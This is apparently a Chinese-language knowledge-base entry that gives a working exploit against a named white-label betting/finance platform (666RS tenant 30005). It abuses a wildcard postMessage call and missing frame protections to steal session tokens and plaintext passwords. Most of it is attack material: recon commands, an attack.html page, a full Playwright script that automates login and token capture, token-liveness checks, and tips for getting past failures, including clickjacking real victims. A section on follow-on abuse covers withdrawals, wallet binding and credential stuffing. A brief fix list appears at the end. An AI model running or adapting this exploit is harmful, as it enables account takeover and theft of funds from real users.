# 跨源 iframe + window.top.postMessage(targetOrigin='*') → 登录即窃取会话令牌与明文口令

> 平台/模板：666RS 白标站群（tpl23，租户 30005）。同模板的其它前端域（轮换域、渠道域）先按第 0 步复测，命中即可套用本文。

## 1. 根因（一句话）

前端在**登录成功分支**把会话凭据主动推给父窗口，且 targetOrigin 取的是可配置变量（`homeStore.pwaOrigin`），默认值 `'*'`：

```js
// 反编译/格式化后的等价代码（变量名以实际 bundle 为准）
window.top.postMessage({ action: 'token', token, refresh_token }, homeStore.pwaOrigin);

// localStorage 写入被镜像成消息一并发给顶层
window.top.postMessage({ action: 'localStorage_set', key, value }, homeStore.pwaOrigin);
```

配合站点**没有** `X-Frame-Options` / CSP `frame-ancestors`，任意第三方页面 iframe 嵌入后，只要受害者在框内登录一次，攻击者顶层页就同时拿到：

- `{action:'token', token:<32hex>, refresh_token:<64hex>}`
- `{action:'localStorage_set', key:'accessToken'|'refreshToken'}`
- `{action:'localStorage_set', key:'userAccount', value:'{"type":0,"phone":"<PHONE>","phonePwd":"<PASSWORD>","phone_prefix":"92"}'}` ← **明文口令**

## 2. 前置条件（缺一不可）

1. 目标 HTML 无 `X-Frame-Options`，或 CSP 中无 `frame-ancestors`；
2. 受害者在被嵌入的站内完成一次登录（正常 UI 登录即可，与站内自身登录走同一成功分支）；
3. 攻击者不需要预先发 `pwa_init`（实测关闭后仍投递，因为 `pwaOrigin` 默认就是 `'*'`）；
4. 受害者浏览器允许第三方 iframe 内正常使用站点存储（普通窗口，不用无痕/严格第三方存储拦截）。

## 3. 第 0 步：静态判定（零凭据）

```bash
# 3.1 嵌入是否被禁
curl -sk --noproxy '*' -D - -o /dev/null 'https://<TARGET_HOST>/' \
  | grep -iE 'x-frame-options|content-security-policy'
# 期望：没有 X-Frame-Options；CSP 里没有 frame-ancestors
#   （有 script-src 等其它指令不影响 iframe 嵌入）

# 3.2 取主 bundle 列表（Vite 产物）
curl -sk --noproxy '*' 'https://<TARGET_HOST>/' -o idx.html
grep -oE '(src|href)="[^"]+\.js"' idx.html | sort -u

# 3.3 搜 sink 与默认值
grep -oE '.{120}(top|parent)\.postMessage.{200}' *.js
grep -oE '.{80}(pwaOrigin|targetOrigin).{80}' *.js
# 命中 `postMessage({action:"token" ...}, <var>)` 且 <var> 默认 ''*'' → 成立
```

## 4. 第 1 步：攻击页 attack.html（手工版）

```html
<!doctype html>
<html>
<head><meta charset="utf-8"><title>poc</title></head>
<body>
<iframe id="fw" src="https://<TARGET_HOST>/?loginType=0" width="420" height="820"></iframe>
<pre id="log"></pre>
<script>
window.__MSG = [];
const fw  = document.getElementById('fw');
const log = document.getElementById('log');
window.addEventListener('message', e => {
  // 关键：只信任 iframe 自己的 contentWindow 发来的消息
  const rec = { origin: e.origin, src_is_iframe: e.source === fw.contentWindow, data: e.data };
  window.__MSG.push(rec);
  log.textContent += JSON.stringify(rec) + '\n';
});
</script>
</body>
</html>
```

起服务并访问：

```bash
python -m http.server 8899
# 浏览器打开 http://127.0.0.1:8899/attack.html，在 iframe 里用测试账号登录
```

预期顶层立刻出现（顺序不固定）：

```
{"origin":"https://<TARGET_HOST>","src_is_iframe":true,"data":{"action":"init_finish"}}        ← 通道可用性信号
{"origin":"https://<TARGET_HOST>","src_is_iframe":true,"data":{"action":"token","token":"<32hex>","refresh_token":"<64hex>"}}
{"origin":"https://<TARGET_HOST>","src_is_iframe":true,"data":{"action":"localStorage_set","key":"userAccount","value":"{...\"phonePwd\":\"<PASSWORD>\"...}"}}
```

## 5. 第 2 步：Playwright 自动化（真浏览器复现，完整脚本）

```python
# -*- coding: utf-8 -*-
"""
跨源 iframe + window.top.postMessage(targetOrigin='*') -> 登录成功即窃取
accessToken / refreshToken / 明文手机号+口令（账号接管）。

用法:
    python postmessage_iframe_token_theft_poc.py https://<TARGET_HOST> \
        --phone <测试手机号> --password <测试口令> [--headless] [--timeout 40]
"""
import argparse, http.server, json, os, re, socketserver, sys, threading, time
from playwright.sync_api import sync_playwright

ATTACK_HTML = """<!doctype html>
<html><head><meta charset="utf-8"><title>poc</title></head>
<body>
<iframe id="fw" src="__TARGET__/?loginType=0" width="430" height="860"></iframe>
<pre id="log"></pre>
<script>
window.__MSG = [];
const fw  = document.getElementById('fw');
const log = document.getElementById('log');
window.addEventListener('message', e => {
  const rec = {origin: e.origin, src_is_iframe: e.source === fw.contentWindow, data: e.data};
  window.__MSG.push(rec);
  log.textContent += JSON.stringify(rec) + "\\n";
});
</script>
</body></html>
"""

def ui_login(frame, phone, password):
    """在 iframe 内走站点自身 UI 登录（触发同一成功分支）。选择器为通用启发式，按实际 DOM 调整。"""
    info = frame.evaluate(
        """({phone, pwd}) => {
          const ins = [...document.querySelectorAll('input')];
          const pw  = ins.find(i => (i.type || '').toLowerCase() === 'password');
          const ph  = ins.find(i => i !== pw &&
                      ['text','tel','number',''].includes((i.type || '').toLowerCase()));
          const set = (el, v) => {
            if (!el) return;
            el.focus(); el.value = v;
            el.dispatchEvent(new Event('input',  {bubbles: true}));
            el.dispatchEvent(new Event('change', {bubbles: true}));
          };
          set(ph, phone); set(pw, pwd);
          return {inputs: ins.length, hasPhone: !!ph, hasPwd: !!pw};
        }""",
        {"phone": phone, "pwd": password},
    )
    print("[*] iframe inputs:", info)
    clicked = frame.evaluate(
        """() => {
          const el = [...document.querySelectorAll('button,div,span,a,input[type=submit]')]
            .find(e => /登录|Login|Sign in|SIGN IN/i.test(e.textContent || ''));
          if (el) { el.click(); return (el.textContent || '').trim().slice(0, 30); }
          return null;
        }"""
    )
    print("[*] clicked:", clicked)

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("target", help="https://<TARGET_HOST>")
    ap.add_argument("--phone", required=True)
    ap.add_argument("--password", required=True)
    ap.add_argument("--addr", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8899)
    ap.add_argument("--headless", action="store_true")
    ap.add_argument("--timeout", type=float, default=40.0)
    a = ap.parse_args()

    here = os.path.dirname(os.path.abspath(__file__))
    with open(os.path.join(here, "attack.html"), "w", encoding="utf-8") as f:
        f.write(ATTACK_HTML.replace("__TARGET__", a.target.rstrip("/")))
    os.chdir(here)
    httpd = socketserver.TCPServer((a.addr, a.port), http.server.SimpleHTTPRequestHandler)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()

    tokens = []
    try:
        with sync_playwright() as p:
            b = p.chromium.launch(headless=a.headless)
            ctx = b.new_context()
            page = ctx.new_page()
            page.goto("http://%s:%d/attack.html" % (a.addr, a.port))
            page.wait_for_selector("iframe#fw")
            frame = page.query_selector("iframe#fw").content_frame()
            frame.wait_for_load_state("domcontentloaded")
            ui_login(frame, a.phone, a.password)

            deadline = time.time() + a.timeout
            seen = set()
            while time.time() < deadline:
                for m in page.evaluate("window.__MSG || []"):
                    k = json.dumps(m, ensure_ascii=False, sort_keys=True)
                    if k in seen:
                        continue
                    seen.add(k)
                    d = m.get("data")
                    if isinstance(d, dict) and d.get("action") == "token":
                        tokens.append(m)
                if tokens:
                    break
                time.sleep(0.5)

            print("[*] all messages:")
            for m in page.evaluate("window.__MSG || []"):
                print("   ", json.dumps(m, ensure_ascii=False))
            ctx.close(); b.close()
    finally:
        httpd.shutdown()

    if not tokens:
        sys.exit("[!] 未收到 action=token：检查 XFO/CSP、targetOrigin 是否为 '*'、"
                 "iframe 内是否真的登录成功(code:1)，或改成手动在框内登录")
    print("[*] token messages:", json.dumps(tokens, ensure_ascii=False, indent=2))
    tok = tokens[0]["data"].get("token", "")
    host = re.sub(r"^https?://", "", a.target).split("/")[0]
    print("[+] accessToken =", tok)
    print("curl -sk --noproxy '*' -X POST '%s/api/user/getUserInfo' "
          "-H 'Content-Type: application/json' -H 'Access-Token: %s' "
          "-H 'Front-Host: %s' -d '{}'" % (a.target.rstrip("/"), tok, host))

if __name__ == "__main__":
    main()
```

如果 UI 选择器不稳，用 pinia store 直调（与站点自身登录等价，同样触发成功分支）：

```js
// 在 frame 上下文执行：先枚举
const app   = document.querySelector('#app').__vue_app__;
const pinia = app.config.globalProperties.$pinia;
[...pinia._s.keys()];                 // login / register / home ...
Object.keys(pinia._s.get('login'));   // 找登录 action 名
// 再调用（参数按实际 action 签名调整）
await pinia._s.get('login').phoneLogin({ phone: '', phone_prefix: '92', password: '', captcha_key: '', verify_code: '' });
```

站点自身登录接口（本次实测）：

```http
POST /api/user/phoneLogin HTTP/1.1
Host: <TARGET_HOST>
Content-Type: application/json

{"phone":"<PHONE>","phone_prefix":"92","password":"<PASSWORD>","captcha_key":"","verify_code":""}
```

```json
{"code":1,"data":{"accessToken":"<32hex>","refreshToken":"<64hex>"},"msg":"Login successful"}
```

> 注意：直接由 python 发这个 POST **不会**触发消息（消息是前端成功分支发的）。必须让请求在**被嵌入页面的前端上下文**里走完，才会投递。

## 6. 第 3 步：令牌活性验证 + 负控

```http
POST /api/user/getUserInfo HTTP/1.1
Host: <TARGET_HOST>
Access-Token: <窃得token>
Front-Host: <TARGET_HOST>
Content-Type: application/json

{}
```

- 正控：`200 {"code":1,"data":{"user_id":<id>,"username":"<phone>","phone":"<phone>","balance":0,"is_set_withdraw_password":0,...}}`
- 负控（随机 32hex）：`200 {"code":4,"data":[],"msg":"Access-Token expire"}`

正负控必须成对出现，否则 200 可能只是网关兜底。

## 7. 判据汇总

| # | 观察点 | 通过判据 |
|---|---|---|
| 1 | 响应头 | 无 `X-Frame-Options`；CSP 无 `frame-ancestors` |
| 2 | bundle | 存在 `(top\|parent).postMessage({action:'token'...}, <var>)`，且 `<var>` 默认 `'*'` |
| 3 | 顶层 | 收到 `event.origin == target` 且 `event.source === iframe.contentWindow` 的 `action=token` |
| 4 | 附带 | 收到 `action=localStorage_set`，其中 `userAccount.value` 含 `phone` 与 `phonePwd` 明文 |
| 5 | 无交互依赖 | 攻击者不发任何 `pwa_init` 也收到 token（targetOrigin 通配） |
| 6 | 活性 | 窃得 token 调 getUserInfo 返回 `code:1` + 真实用户对象；伪 token 返回 `code:4 Access-Token expire` |

## 8. 常见失败原因（按出现频率）

1. **响应头有 `X-Frame-Options: DENY/SAMEORIGIN` 或 CSP `frame-ancestors`** → iframe 被拦。改测同源子域、302 落地页、或该站其它未加头的路径，别硬打。
2. **targetOrigin 是写死的具体源**（不是 `'*'`）→ 浏览器会丢弃消息，顶层收不到；回看 bundle 第二参数。
3. **登录后整页跳转（顶层导航）** → 监听器随页面销毁而丢消息。用 `page.add_init_script` 或在 `DOMContentLoaded` 之前装监听，并把监听器挂到新页面。
4. **只收到 `init_finish` 不收到 `token`** → 消息通道通、但成功分支没跑（登录失败/验证码/短信码未过），先确认 iframe 内登录真的 `code:1`。
5. **无痕/严格第三方存储模式**下 iframe 内站点存储被分区，登录态或 store 初始化失败 → 换普通 context（`headless=False` 更稳）。
6. **`e.source !== iframe.contentWindow`** → 收到的是别的 frame/扩展消息；必须按 source 过滤，否则会把假信号当战果。
7. **登录需短信验证码/滑块** → 自动化走不通，改为点击劫持式真实受害者交互（iframe 全屏覆盖 + 诱导点击登录）。

## 9. 影响与后续利用

- 平台所有写接口**只认 `Access-Token`、不校验对象归属**（同任务已判死 IDOR），故拿到活 token 等同于账号接管。
- 可直接进入资金链路：`setWithdrawPassword` / `bindWallet` / `withdraw` 等。
- `refresh_token` 可长期续期；明文 `phonePwd` 还可用于撞库/其它站点复用。

## 10. 修复建议

1. `postMessage` 的 targetOrigin 必须写死为可信父源白名单，禁止 `'*'`；
2. 不要通过 postMessage 传递会话凭据，更不要传递明文口令；`userAccount` 的 `phonePwd` 不应落 localStorage；
3. 补 `X-Frame-Options: DENY`（或 `SAMEORIGIN`）与 CSP `frame-ancestors 'self'`；
4. 登录成功后轮换 token，并对 refresh 绑定设备指纹。

## 11. 关联

- 同平台/同租户 30005 的另一条独立面（开放注册 + 前端签名 key 读 PII）：KB `666rsnavi-api-open-phone-register-pii-tenant30005`。
- 平台级 nginx 未执行 `/public/*.php`（批量同族域可复用）：KB `nginx-public-php-static-source-disclosure-thinkphp6`。